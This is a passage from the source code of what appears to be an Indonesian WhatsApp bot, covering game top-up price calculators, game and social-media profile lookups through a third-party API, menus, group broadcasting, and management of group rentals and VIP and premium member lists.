1980 + Bonus 260 OS = Rp ${toRupiah(129.90*tekhsr)}
3280 + Bonus 600 OS = Rp ${toRupiah(199.90*tekhsr)}
6480 + Bonus 1600 OS = Rp ${toRupiah(399.90*tekhsr)}

Express Supply Pass = Rp ${toRupiah(19.90*tekhsr)}`
)
  }
  break;                             
    case 'kachi': {
if (!text) return reply('Masukkan Rate nya, Contoh : .kachi 2900')        
  	let tekachi = text.split(' ')[0]
  if (isNaN(tekachi)) return reply('Masukan hanya angka yah')
  reply(`*RATE KACHI R${tekachi}*

140💎 = Rp ${toRupiah(9.19*tekachi)}
280💎 = Rp ${toRupiah(18.38*tekachi)}
355💎 = Rp ${toRupiah(22.99*tekachi)}
425💎 = Rp ${toRupiah(27.58*tekachi)}
565💎 = Rp ${toRupiah(36.77*tekachi)}
716💎 = Rp ${toRupiah(46.99*tekachi)}
1446💎 = Rp ${toRupiah(94.99*tekachi)}
2976💎 = Rp ${toRupiah(189.99*tekachi)}
7502💎 = Rp ${toRupiah(467*tekachi)}`
)
  }
  break;              
case 'socl': {
if (!text) return reply('Masukkan Rate nya, Contoh : .soc 2900')
if (!itsMeDica && !isAdmins) return reply('Fitur Khusus admin!')
if (!m.isGroup) return reply('Fitur Khusus Group!')
      
  	let teksoc = text.split(' ')[0]
  if (isNaN(teksoc)) return reply('Masukan hanya angka yah')
  reply(`*MLA R${teksoc}*

86   💎 = Rp ${toRupiah(6.4*teksoc)}
172  💎 = Rp ${toRupiah(12.7*teksoc)}
257  💎 = Rp ${toRupiah(19.1*teksoc)}
344  💎 = Rp ${toRupiah(25.4*teksoc)}
429  💎 = Rp ${toRupiah(31.8*teksoc)}
514  💎 = Rp ${toRupiah(38.2*teksoc)}
600  💎 = Rp ${toRupiah(44.6*teksoc)}
706  💎 = Rp ${toRupiah(51*teksoc)}
878  💎 = Rp ${toRupiah(63.7*teksoc)}
963  💎 = Rp ${toRupiah(70.1*teksoc)}
1050 💎 = Rp ${toRupiah(76.4*teksoc)}
1135 💎 = Rp ${toRupiah(82.8*teksoc)}
1220 💎 = Rp ${toRupiah(89.2*teksoc)}
1412 💎 = Rp ${toRupiah(102*teksoc)}
1584 💎 = Rp ${toRupiah(114.7*teksoc)}
1669 💎 = Rp ${toRupiah(121.1*teksoc)}
1756 💎 = Rp ${toRupiah(127.4*teksoc)}
1841 💎 = Rp ${toRupiah(133.8*teksoc)}
2195 💎 = Rp ${toRupiah(153.2*teksoc)}
2539 💎 = Rp ${toRupiah(178.6*teksoc)}
2901 💎 = Rp ${toRupiah(204.2*teksoc)}
3073 💎 = Rp ${toRupiah(216.9*teksoc)}
3688 💎 = Rp ${toRupiah(255.6*teksoc)}
4394 💎 = Rp ${toRupiah(306.6*teksoc)}
5532 💎 = Rp ${toRupiah(383.6*teksoc)}
6238 💎 = Rp ${toRupiah(434.6*teksoc)}
7727 💎 = Rp ${toRupiah(536.8*teksoc)}
9288 💎 = Rp ${toRupiah(638*teksoc)}
Twilight = Rp ${toRupiah(41.9*teksoc)}
Weekly Pass 1 = Rp ${toRupiah(7.92*teksoc)}
Weekly Pass 2 = Rp ${toRupiah(15.84*teksoc)}
Weekly Pass 3 = Rp ${toRupiah(23.76*teksoc)}
Weekly Pass 4 = Rp ${toRupiah(31.68*teksoc)}
Weekly Pass 5 = Rp ${toRupiah(39.6*teksoc)}`
)
  }
  break
    case 'fifa': {
if (!text) return reply('Masukkan Rate nya, Contoh : .fifa 2900')        
  	let tekachi = text.split(' ')[0]
  if (isNaN(tekachi)) return reply('Masukan hanya angka yah')
  reply(`*RATE FIFA R${tekachi}*

50 FIFA POINTS = Rp ${toRupiah(1.90*tekachi)}
100 FIFA POINTS= Rp ${toRupiah(3.40*tekachi)}
150 FIFA POINTS = Rp ${toRupiah(4.90*tekachi)}
500 FIFA POINTS = Rp ${toRupiah(13.90*tekachi)}
1050 FIFA POINTS = Rp ${toRupiah(23.90*tekachi)}
2200 FIFA POINTS = Rp ${toRupiah(44.90*tekachi)}
5750 FIFA POINTS = Rp ${toRupiah(119.90*tekachi)}
12000 FIFA POINTS = Rp ${toRupiah(239.90*tekachi)}
17500 FIFA POINTS = Rp ${toRupiah(329.90*tekachi)}
26000 FIFA POINTS = Rp ${toRupiah(479.90*tekachi)}`
)
  }
  break;                              
	
	//✄┈┈┈⟬ *FITUR STALK* ⟭ •
case 'mlstalk': case 'stalkml': {
  if (!text) return reply('Idnya mana?')
  const ea = text.split(' ');
  if (!ea[1]) return reply('Idnya mana?')
  try {
    const mlResult = await stalkml(ea[0], ea[1]);
    if (mlResult.includes('Gagal')) {
      return reply('ID tidak ditemukan..');
    }
    reply(`_*Mobile Legend*_
*Nickname:* ${mlResult}
*ID:* ${ea[0]} (${ea[1]})`);
  } catch (error) {
    return reply('Terjadi kesalahan saat mencari data Mobile Legends.');
  }
}
break;

case 'ffstalk': case 'stalkff': {
  if (!text) return reply('Idnya mana?')
  try {
    const ffResult = await stalkff(args[0]);
    if (ffResult.includes('Gagal')) {
      return reply('ID tidak ditemukan.');
    }
    reply(`_*Free Fire*_
*Nick:* ${ffResult}
*ID:* ${args[0]}`);
  } catch (error) {
    return reply('Terjadi kesalahan saat mencari data Free Fire.');
  }
}
break;
case 'stalkgh': case 'stalkgithub': case 'ghstalk': case 'githubstalk': {
	if (!text) return reply(`sertakan username\nContoh ${prefix+command} Virtual-Dimension`)
	reply(mess.wait) 
  let apiUrl = `https://api.lolhuman.xyz/api/github/${text.split(' ')[0]}?apikey=${global.lolkey}`;
  let res = await fetch(apiUrl);
  if (!res.ok) throw await res.text();
  let result = await res.json();

  let caption = `
Name: ${result.result.name}
Followers: ${result.result.followers}
Following: ${result.result.following}
Public Repos: ${result.result.public_repos}
Public Gists: ${result.result.public_gists}
Type: ${result.result.type}
Company: ${result.result.company || 'N/A'}
Location: ${result.result.location || 'N/A'}
Email: ${result.result.email || 'N/A'}
Bio: ${result.result.bio}
  `;

  let avatarUrl = result.result.avatar;
  
  dica.sendMessage(from, { 
    image: { 
      url: avatarUrl 
    },
    caption: caption
  }, { 
    quoted: m 
  });
  }
  break
  case 'instagramstalk': case 'stalkinstagram': case 'igstalk': case 'stalkig': {
  	if (!text) return reply(`sertakan username\nContoh ${prefix+command} Virtual-Dimension`)
  reply(mess.wait)
  let apiUrl = `https://api.lolhuman.xyz/api/stalkig/${text}?apikey=${global.lolkey}`;
  let res = await fetch(apiUrl);
  if (!res.ok) throw await res.text();
  let result = await res.json();

  let caption = `
Username: ${result.result.username}
Full Name: ${result.result.fullname}
Posts: ${result.result.posts}
Followers: ${result.result.followers}
Following: ${result.result.following}
Bio: ${result.result.bio}
  `;

  let photoUrl = result.result.photo_profile;
  
  dica.sendMessage(from, { 
    image: { 
      url: photoUrl 
    },
    caption: caption
  }, { 
    quoted: m 
  });
  }
  break;
  case 'tiktokstalk': case 'stalktiktok': case 'ttstalk': case 'stalktt': {
  	if (!text) return reply(`sertakan username\nContoh ${prefix+command} Virtual-Dimension`)
  reply(mess.wait)
  let apiUrl = `https://api.lolhuman.xyz/api/stalktiktok/${text}?apikey=${global.lolkey}`;
  let res = await fetch(apiUrl);
  if (!res.ok) throw await res.text();
  let result = await res.json();

  let caption = `
Username: ${result.result.username}
Nickname: ${result.result.nickname}
Bio: ${result.result.bio}
Followers: ${result.result.followers}
Following: ${result.result.followings}
Likes: ${result.result.likes}
Videos: ${result.result.video}
  `;

  let photoUrl = result.result.user_picture;
  
  dica.sendMessage(from, { 
    image: { 
      url: photoUrl 
    },
    caption: caption
  }, { 
    quoted: m 
  });
  }
  break;
  case 'twitterstalk': case 'twstalk': case 'stalktwitter': case 'stalktw': {
  	if (!text) return reply(`sertakan username\nContoh ${prefix+command} Virtual-Dimension`)
  reply(mess.wait)
  let apiUrl = `https://api.lolhuman.xyz/api/twitter/${text}?apikey=${global.lolkey}`;
  let res = await fetch(apiUrl);
  if (!res.ok) throw await res.text();
  let result = await res.json();

  let caption = `
Name: ${result.result.name}
Screen Name: ${result.result.screen_name}
Description: ${result.result.description}
Followers: ${result.result.followers}
Following: ${result.result.following}
Tweets: ${result.result.tweet}
Joined: ${result.result.joined}
  `;

  let profilePictureUrl = result.result.profile_picture;

  dica.sendMessage(from, {
    image: {
      url: profilePictureUrl
    },
    caption: caption
  }, {
    quoted: m
  });
  }
  break;
  case 'stalkyt': case 'stalkyoutube': case 'ytstalk': case 'youtubestalk': {
  	if (!text) return reply(`sertakan username\nContoh ${prefix+command} Virtual-Dimension`)
  reply(mess.wait)
  const response = await fetch(`https://api.lolhuman.xyz/api/ytchannel?apikey=${global.lolkey}&query=${text}`);
  const data = await response.json();
  
  let replyMsg = 'Hasil pencarian YouTube:\n\n';
  const maxResults = Math.min(data.result.length, 5); // Membatasi hingga 5 hasil
  
  for (let i = 0; i < maxResults; i++) {
    const result = data.result[i];
    replyMsg += `Channel Name: ${result.channel_name}\n`;
    replyMsg += `Channel About: ${result.channel_about}\n`;
    replyMsg += `Channel Created: ${result.channel_created}\n`;
    replyMsg += `Channel Picture: ${result.channel_picture.medium.url}\n\n`;
  }
  
  reply(replyMsg);
}
break;
 case 'codstalk':
case 'stalkcod': {
  if (!text) return reply(`Sertakan ID.\nContoh: ${prefix + command} 6290150021186841472`);

  reply(mess.wait);

  const response = await fetch(`https://api.lolhuman.xyz/api/codm/${text}?apikey=${global.lolkey}`);
  const data = await response.json();

  const result = data.result;
  reply(result);

  
}
break;
case 'cocstalk':
case 'stalkcoc': {
  if (!text) return reply(`Sertakan ID.\nContoh: ${prefix + command} 99VVQC898`);

  reply(mess.wait);

  const response = await fetch(`https://api.lolhuman.xyz/api/coc/player/${text}?apikey=${global.lolkey}`);
  const data = await response.json();

  const result = data.result;

  const user = result.user;
  const clan = result.clan;
  const league = result.league;
  const troops = result.troops;
  const heroes = result.heroes;
  const spells = result.spells;
  const achievements = result.achievements;

  let message = `=== Profil Player ===\n`;
  message += `Tag: ${user.tag}\n`;
  message += `Nama: ${user.name}\n`;
  message += `Town Hall Level: ${user.townHall}\n`;
  message += `Level: ${user.level}\n`;
  message += `Trophies: Current - ${user.trophies.current}, Best - ${user.trophies.best}\n`;
  message += `War Stars: ${user.warStars}\n`;
  message += `Attack Wins: ${user.attackWins}\n`;
  message += `Defense Wins: ${user.defenseWins}\n`;
  message += `Builder Hall: ${user.builderHall}\n`;
  message += `Versus Trophies: Current - ${user.versusTrophies.current}, Best - ${user.versusTrophies.best}\n`;
  message += `Versus Battle Wins: ${user.versusBattleWins}\n`;
  message += `Donations: ${user.donations}\n`;
  message += `Donations Received: ${user.donationsReceived}\n\n`;

  message += `=== Clan ===\n`;
  message += `Tag: ${clan.tag}\n`;
  message += `Nama: ${clan.name}\n`;
  message += `Level: ${clan.level}\n`;
  message += `Icon: ${clan.icon}\n\n`;

  message += `=== League ===\n`;
  message += `Nama: ${league.name}\n`;
  message += `Icon: ${league.icon}\n\n`;

  message += `=== Troops ===\n`;
  message += `${troops}\n\n`;

  message += `=== Heroes ===\n`;
  message += `${heroes}\n\n`;

  message += `=== Spells ===\n`;
  message += `${spells}\n\n`;

  message += `=== Achievements ===\n`;
  message += `${achievements}\n\n`;

  reply(message);

  
}
break;
case 'stalkhdi':
case 'hdistalk': {
  if (!text) return reply(`Sertakan ID.\nContoh: ${prefix + command} 291756557`);

  reply(mess.wait);

  const response = await fetch(`https://api.lolhuman.xyz/api/higghdomino/${text}?apikey=${api.lolhunan}`);
  const data = await response.json();

  const result = data.result;

  let message = `=== Username: ${result} ===`;

  reply(message);

  
}
break;
case 'stalksm':
case 'smistalk': {
  if (!text) return reply(`Sertakan ID.\nContoh: ${prefix + command} 291756557`);

  reply(mess.wait);

  const response = await fetch(`https://api.lolhuman.xyz/api/sausageman/${text}?apikey=${api.lolhunan}`);
  const data = await response.json();

  const result = data.result;

  let message = `=== Username: ${result} ===`;

  reply(message);

  
}
break;
case 'pubgstalk':
case 'stalkpubg': {
  if (!text) return reply(`Sertakan ID.\nContoh: ${prefix + command} 99VVQC898`);

  reply(mess.wait);

  const response = await fetch(`https://api.lolhuman.xyz/api/pubg/${text}?apikey=${global.lolkey}`);
  const data = await response.json();

  const result = data.result;

  let message = `=== Username: ${result}===`

  reply(message);

  
}
break;
	//━━━━━━━━━━━━━━━[ MAIN MENU ]━━━━━━━━━━━━━━━━━//              
  
      case 'simi': case 'kilaa': case 'kila':{
if (!text) return reply(`Apa?`)
  
    const modifiedText = text.replace(/simi/gi, 'kilaa')
  fetch(`https://api.lolhuman.xyz/api/simi?apikey=${global.lolkey}&text=${encodeURIComponent(modifiedText)}&badword=true`)
    .then(res => res.json())
    .then(data => {
      const result = data.result
      const modifiedResult = result.replace(/simi/gi, 'kilaa')
      reply(modifiedResult)
    })
    .catch(err => {
      console.error(err)
      reply(`Terjadi kesalahan saat meminta respon simi. Silakan coba lagi nanti.`)
    })
  }
  break
  case 'sewa': case 'sewabot':
                   var teks = mess.sewa
                   reply(teks)
                   break
case 'rules': 
reply(mess.rules)
break;
case 'runtime':
let respon_nya = `Runtime : ${runtime(process.uptime())}`
reply(respon_nya)
break 
  //━━━━━━━━━━━━━━━[ MENU ]━━━━━━━━━━━━━━━━━//      
  case "help" : {
	let anu = `Fitur ${command} tidak tersedia. Mungkin maksud Anda ${prefix}menu`
reply(anu);          
}              
break;              

case "req": {
  reply('_Request Anda telah diteruskan ke owner. Terima kasih atas Sarannya!_')
  const teks = `Ada Permintaan Request nih kak Dari ${pushname}
  
  ${text}`
  dica.sendMessage(ownerr+"@s.whatsapp.net",{text: `${teks}`}, {quoted: m})
}
break;
  case "ownermenu": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mowner)
  }
  break        
  case "convert": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.convert)
  }
  break        
  case "downloader": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mdownl)
  }
  break        
  case "menugroup": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mgroup)
  }
  break        
  case "menupremium": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mprem)
  }
  break        
  case "menustalk": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mstalk)
  }
  break        
  case "calcml": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mcalc)
  }
  break        
  case "rate": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mrate)
  }
  break        
  case "storemenu": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mstore)
  }
  break        
case "mainmenu": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mmain)
  }
  break        
  case "allmenu": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  reply(global.mfun)
  }
  break
case "menu": {
  if (isBanned) return m.reply(`*You Have Been Banned*`);
  // if (!itsMeDica) throw mess.owner
  //if (isGroup) return m.reply('Untuk akses Fitur Topup Mandiri, silahkan gunakan di Private Chat Bot!')
  
  const menuText = `*${ucapanWaktu} Kak ${pushname ? pushname : "Anon"}.*
Berikut adalah daftar menu yang tersedia.


===============================
*DETAIL INFORMASI AKUN*

*Nama :* ${m.pushName} 
*UID     :* ${sender.replace("@s.whatsapp.net", "")}
===============================
${global.msimple}


_*${packname} *_`;

dica.sendText(m.chat, menuText, m);
}
break;
case 'bc': case 'broadcast': {
if (!itsMeDica) return reply(`Command ${command} Hanya Khusus Owner`)
if (args.length < 2) return reply(`Kirim perintah ${command} teks`)
let getJidGroup = await dica.groupFetchAllParticipating()
let jidGroup = Object.entries(getJidGroup).slice(0).map(entry => entry[1])
let jidGrup = jidGroup.map(v => v.id)
let teks = `${q}`
reply(`*Otw Mengirim*`)
for (let i of jidGrup) {
let gcMetadata = await dica.groupMetadata(i)
let partcipant = await gcMetadata.participants
await sleep(3000)
dica.sendMessage(i, {text:`「 ${global.packname} 」\n\n` + teks })
}
reply(`Sukses Mengirim Broadcast Ke ${jidGrup.length} Group`)
}
break
case 'listsewa':
if (!itsMeDica) return reply(mess.owner)
            let list_sewa_list = `*LIST-SEWA-GROUP*\n\n*Total:* ${sewa.length}\n\n`
            let data_array = [];
            for (let x of sewa) {
                
                list_sewa_list += `*Name:* ${await getGcName(x.id)}\n*ID :* ${x.id}\n`
                if (x.expired === 'PERMANENT' || (typeof x.expired === 'number' && x.expired > 99999999990000)) {
                    list_sewa_list += `*Expire :* PERMANENT\n\n`
                } else {
                    let ceksewa = ms(x.expired - Date.now())
                    list_sewa_list += `*Expire :* ${ceksewa.days} hari, ${ceksewa.hours} jam ${ceksewa.minutes} menit ${ceksewa.seconds} detik\n\n`
                }
            }
            dica.sendMessage(from, { text: list_sewa_list }, { quoted: m })
            break
case 'addsewa':{
  if (!itsMeDica) return reply(mess.owner)
  if (!text) return reply(`Gunakan: ${prefix+command} *link_grup waktu*\nContoh: ${prefix+command} https://chat.whatsapp.com/xxx 30d\n\n*Waktu:* d=hari, h=jam, m=menit (contoh: 7d, 12h, 30m)`)
  let ini_linknyaa = (text.split(' ')[0] || '').trim()
  let ini_waktunya = (text.split(' ')[1] || '').trim()
  if (!ini_waktunya) return reply(`Format: ${prefix+command} *link_grup waktu*\nContoh: ${prefix+command} https://chat.whatsapp.com/xxx 30d`)
  if (!isUrl(ini_linknyaa)) return reply('Link grup tidak valid. Harus berformat https://chat.whatsapp.com/...')
  var ini_urrrl = ini_linknyaa.split('https://chat.whatsapp.com/')[1] || ini_linknyaa.split('chat.whatsapp.com/')[1]
  if (!ini_urrrl) return reply('Link invite tidak valid.')
  try {
    var data = await dica.groupAcceptInvite(ini_urrrl)
  } catch (e) {
    return reply('Gagal join grup: ' + (e.message || 'link invalid/expired'))
  }
  if (_sewa.checkSewaGroup(data, sewa)) return reply(`Bot sudah disewa di grup tersebut!`)
  _sewa.addSewaGroup(data, ini_waktunya, sewa)
  reply(`Berhasil menambah sewa grup. Masa sewa: ${ini_waktunya}. Saat habis, bot akan keluar otomatis.`)
  }
  break
  case 'delsewa':
if (!itsMeDica) return reply(mess.owner)
if (!m.isGroup) return reply(`Perintah ini hanya bisa di grup yang menyewa bot`)
if (!isSewa) return reply(`Bot tidak disewa di grup ini`)
const posSewa = _sewa.getSewaPosition(args[1] ? args[1] : from, sewa)
if (posSewa === null) return reply(`Data sewa grup tidak ditemukan`)
sewa.splice(posSewa, 1)
fs.writeFileSync('./src/sewa.json', JSON.stringify(sewa, null, 2))
reply(`Sewa grup berhasil dihapus.`)
break
case 'checksewa':
case 'ceksewa':
  if (!m.isGroup) return reply(mess.group)
  if (!isSewa) return reply(`Bot tidak disewa pada grup ini!`)
  var expire = _sewa.getSewaExpired(from, sewa)
  if (typeof expire === 'number' && expire > 99999999990000) {
    return reply(`Sewa grup ini *PERMANEN* (tanpa batas waktu).`)
  }
  var remainingTime = expire - Date.now()
  var days = Math.floor(remainingTime / (1000 * 60 * 60 * 24))
  var hours = Math.floor((remainingTime % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60))
  var minutes = Math.floor((remainingTime % (1000 * 60 * 60)) / (1000 * 60))
  var remainingTimeString = `Sewa grup ini akan berakhir dalam 
*${days}* hari, *${hours}* jam, *${minutes}* menit lagi.`
  reply(remainingTimeString)
  break;
case 'addvip': {
  if (!itsMeDica) return reply(mess.owner)
  
  if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}addvip <nomor>*`);

  try {
    let silverList = JSON.parse(fs.readFileSync('./src/silver.json', 'utf-8'));
    
    _silver.addsilverUser(Input, args[1], silverList)
    fs.writeFileSync('./src/silver.json', JSON.stringify(silverList, null, 2));
    reply(`Nomor ${Input.split('@')[0]} berhasil ditambahkan sebagai VIP.`);
    dica.sendMessage(Input,{text: `Selamat Kamu jadi member VIP`})
  } catch (error) {
    console.error(error);
    reply('Terjadi kesalahan saat menambahkan VIP.');
  }
  }
  break;
  case 'addvvip': {
  if (!itsMeDica) return reply(mess.owner)
  
  if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}addvvip <nomor>*`);

  try {
    let goldList = JSON.parse(fs.readFileSync('./src/gold.json', 'utf-8'));
    _gold.addgoldUser(Input, args[1], goldList)
    fs.writeFileSync('./src/gold.json', JSON.stringify(goldList, null, 2));
    reply(`Nomor ${Input.split('@')[0]} berhasil ditambahkan sebagai VVIP.`);
    dica.sendMessage(Input,{text: `Selamat Kamu jadi member VVIP`})
  } catch (error) {
    console.error(error);
    reply('Terjadi kesalahan saat menambahkan VVIP.');
  }
  }
  break;
  case 'delvip':{
    if (!itsMeDica) return reply(mess.owner)
    if (args.length < 1) return reply(`Penggunaan :\n*${prefix}delvip* @tag\n*${prefix}delvip* nomor`)
    let silverList = JSON.parse(fs.readFileSync('./src/silver.json', 'utf-8'));
    
      usilver.splice(_silver.getsilverPosition(Input, usilver), 1)
      fs.writeFileSync('./src/silver.json', JSON.stringify(usilver))
      reply(`Nomor ${Input.split('@')[0]} berhasil dihapus dari daftar VIP.`)
    }
    break
  
  case 'delvvip':{
    if (!itsMeDica) return reply(mess.owner)
    
    if (args.length < 1) return reply(`Penggunaan :\n*${prefix}delvvip* @tag\n*${prefix}delvvip* nomor`)
    let goldList = JSON.parse(fs.readFileSync('./src/gold.json', 'utf-8'));
    
      ugold.splice(_gold.getgoldPosition(Input, ugold), 1)
      fs.writeFileSync('./src/gold.json', JSON.stringify(ugold))
      reply(`Nomor ${Input.split('@')[0]} berhasil dihapus dari daftar VVIP.`)
    }
    break
    
 case 'listvip': {
  
  let sortedsilver = usilver.sort((a, b) => {
    if (a.expired === 'PERMANENT') return -1;
    if (b.expired === 'PERMANENT') return 1;
    if (a.expired === b.expired) return 0;
    return a.expired > b.expired ? 1 : -1;
  }).sort((a, b) => {
    if (a.expired === 'PERMANENT' || b.expired === 'PERMANENT') return 0;
    if (a.expired < b.expired) return 1;
    if (a.expired > b.expired) return -1;
    return 0;
  });
  let txt = `List VIP Jumlah: ${usilver.length}\n\n`;
  let men = [];
  for (let i of sortedsilver) {
    men.push(i.id);
    txt += `*ID:* @${i.id.split("@")[0]}\n`;
    if (i.expired === 'PERMANENT') {
      txt += `*Kedaluwarsa:* PERMANENT\n\n`;
    } else {
      let remainingTime = i.expired - Date.now();
      if (isNaN(remainingTime)) {
        txt += `*Kedaluwarsa:* PERMANENT\n\n`;
      } else if (remainingTime <= 0) {
        txt += `*Kedaluwarsa:* Sudah habis\n\n`;
      } else {
        let days = Math.floor(remainingTime / (1000 * 60 * 60 * 24));
        let hours = Math.floor((remainingTime % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));
        let minutes = Math.floor((remainingTime % (1000 * 60 * 60)) / (1000 * 60));
        let seconds = Math.floor((remainingTime % (1000 * 60)) / 1000);
        txt += `*Kedaluwarsa:* ${days} hari, ${hours} jam, ${minutes} menit lagi\n\n`;
      }
    }
  }
  mentions(txt, men, true);
}
  break;
  case 'listvvip':{
  
  let sortedGold = ugold.sort((a, b) => {
    if (a.expired === 'PERMANENT') return -1;
    if (b.expired === 'PERMANENT') return 1;
    if (a.expired === b.expired) return 0;
    return a.expired > b.expired ? 1 : -1;
  }).sort((a, b) => {
    if (a.expired === 'PERMANENT' || b.expired === 'PERMANENT') return 0;
    if (a.expired < b.expired) return 1;
    if (a.expired > b.expired) return -1;
    return 0;
  });
  let txt = `List VVIP Jumlah: ${ugold.length}\n\n`;
  let men = [];
  for (let i of sortedGold) {
    men.push(i.id);
    txt += `*ID:* @${i.id.split("@")[0]}\n`;
    if (i.expired === 'PERMANENT') {
      txt += `*Kedaluwarsa:* PERMANENT\n\n`;
    } else {
      let remainingTime = i.expired - Date.now();
      if (isNaN(remainingTime)) {
        txt += `*Kedaluwarsa:* PERMANENT\n\n`;
      } else if (remainingTime <= 0) {
        txt += `*Kedaluwarsa:* Sudah habis\n\n`;
      } else {
        let days = Math.floor(remainingTime / (1000 * 60 * 60 * 24));
        let hours = Math.floor((remainingTime % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));
        let minutes = Math.floor((remainingTime % (1000 * 60 * 60)) / (1000 * 60));
        let seconds = Math.floor((remainingTime % (1000 * 60)) / 1000);
        txt += `*Kedaluwarsa:* ${days} hari, ${hours} jam, ${minutes} menit lagi\n\n`;
      }
    }
  }
  mentions(txt, men, true);
}
  break;
  case 'addprem': {
  if (!itsMeDica) return reply(mess.owner)
  
  if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}addprem <nomor>*`);

  try {
    let premList = JSON.parse(fs.readFileSync('./src/premium.json', 'utf-8'));
   
    _prem.addPremiumUser(Input, args[1], premList)
    fs.writeFileSync('./src/premium.json', JSON.stringify(premList, null, 2));
    reply(`Nomor ${Input.split('@')[0]} berhasil ditambahkan sebagai PREMIUM.`);
    dica.sendMessage(Input,{text: `Selamat Kamu jadi member PREMIUM
Ketik cekprem untuk melihat status premium kamu`})
  } catch (error) {
    console.error(error);
    reply('Terjadi kesalahan saat menambahkan PREMIUM.');
  }
  }
  break;
    case 'delprem':{
    if (!itsMeDica) return reply(mess.owner)
    if (args.length < 1) return reply(`Penggunaan :\n*${prefix}delprem* @tag\n*${prefix}delprem* nomor`)
      uprem.splice(_prem.getPremiumPosition(Input, uprem), 1)
      fs.writeFileSync('./src/premium.json', JSON.stringify(uprem))
      reply(`Nomor ${Input.split('@')[0]} berhasil dihapus dari daftar PREMIUM.`)
    }
    break
    
    case 'addpatner': {
    if (!itsMeDica) return reply(mess.owner)
    if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}addpatner <nomor>*`);
  
    try {
      let patnerList = JSON.parse(fs.readFileSync('./src/role/patner.json', 'utf-8'));
      if (patnerList.includes(Input)) {
        return reply(`Nomor ${Input.split('@')[0]} sudah terdaftar sebagai patner.`);
      }
      patnerList.push(Input);
      fs.writeFileSync('./src/role/patner.json', JSON.stringify(patnerList, null, 2));
      reply(`Nomor ${Input.split('@')[0]} berhasil ditambahkan sebagai patner.`);
    } catch (error) {
      console.error(error);
      reply('Terjadi kesalahan saat menambahkan patner.');
    }
    }
    break;
    case 'delpatner': {
      if (!itsMeDica) return reply(mess.owner);
      if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}delpatner <nomor>*`);
      
      try {
        let patnerList = JSON.parse(fs.readFileSync('./src/role/patner.json', 'utf-8'));
        if (!patnerList.includes(Input)) {
          return reply(`Nomor ${Input.split('@')[0]} tidak terdaftar sebagai patner.`);
        }
        
        patnerList = patnerList.filter(number => number !== Input);
        fs.writeFileSync('./src/role/patner.json', JSON.stringify(patnerList, null, 2));
        
        reply(`Nomor ${Input.split('@')[0]} berhasil dihapus dari daftar patner.`);
      } catch (error) {
        console.error(error);
        reply('Terjadi kesalahan saat menghapus patner.');
      }
    }
    break;
    
    case 'addvvip': {
    if (!itsMeDica) return reply(mess.owner)
    if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}addvvip <nomor>*`);
  
    try {
      let vvipList = JSON.parse(fs.readFileSync('./src/role/vvip.json', 'utf-8'));
      if (vvipList.includes(Input)) {
        return reply(`Nomor ${Input.split('@')[0]} sudah terdaftar sebagai vvip.`);
      }
      vvipList.push(Input);
      fs.writeFileSync('./src/role/vvip.json', JSON.stringify(vvipList, null, 2));
      reply(`Nomor ${Input.split('@')[0]} berhasil ditambahkan sebagai vvip.`);
    } catch (error) {
      console.error(error);
      reply('Terjadi kesalahan saat menambahkan vvip.');
    }
    }
    break;
    case 'delvvip': {
      if (!itsMeDica) return reply(mess.owner);
      if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}delvvip <nomor>*`);
      
      try {
        let vvipList = JSON.parse(fs.readFileSync('./src/role/vvip.json', 'utf-8'));
        if (!vvipList.includes(Input)) {
          return reply(`Nomor ${Input.split('@')[0]} tidak terdaftar sebagai vvip.`);
        }
        
        vvipList = vvipList.filter(number => number !== Input);
        fs.writeFileSync('./src/role/vvip.json', JSON.stringify(vvipList, null, 2));
        
        reply(`Nomor ${Input.split('@')[0]} berhasil dihapus dari daftar vvip.`);
      } catch (error) {
        console.error(error);
        reply('Terjadi kesalahan saat menghapus vvip.');
      }
    }
    break;
    
    case 'addvip': {
    if (!itsMeDica) return reply(mess.owner)
    if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}addvip <nomor>*`);
  
    try {
      let vipList = JSON.parse(fs.readFileSync('./src/role/vip.json', 'utf-8'));
      if (vipList.includes(Input)) {
        return reply(`Nomor ${Input.split('@')[0]} sudah terdaftar sebagai vip.`);
      }
      vipList.push(Input);
      fs.writeFileSync('./src/role/vip.json', JSON.stringify(vipList, null, 2));
      reply(`Nomor ${Input.split('@')[0]} berhasil ditambahkan sebagai vip.`);
    } catch (error) {
      console.error(error);
      reply('Terjadi kesalahan saat menambahkan vip.');
    }
    }
    break;
    case 'delvvip': {
      if (!itsMeDica) return reply(mess.owner);
      if (!Input) return reply(`Format salah. Silakan ketik: *${prefix}delvip <nomor>*`);
      
      try {
        let vipList = JSON.parse(fs.readFileSync('./src/role/vip.json', 'utf-8'));
        if (!vipList.includes(Input)) {
          return reply(`Nomor ${Input.split('@')[0]} tidak terdaftar sebagai vip.`);
        }
        
        vipList = vipList.filter(number => number !== Input);
        fs.writeFileSync('./src/role/vip.json', JSON.stringify(vipList, null, 2));
        
        reply(`Nomor ${Input.split('@')[0]} berhasil dihapus dari daftar vip.`);
      } catch (error) {
        console.error(error);
        reply('Terjadi kesalahan saat menghapus vip.');
      }
    }
    break;
  
case 'sendsesi':{
createZipArchive();
}
break

case 'cwr': {
if (!text) return reply('Contoh penggunaan:\n.cwr <total_pertandingan> <win_rate_sekarang> <target_win_rate>');
var cwl = text.split(' ');
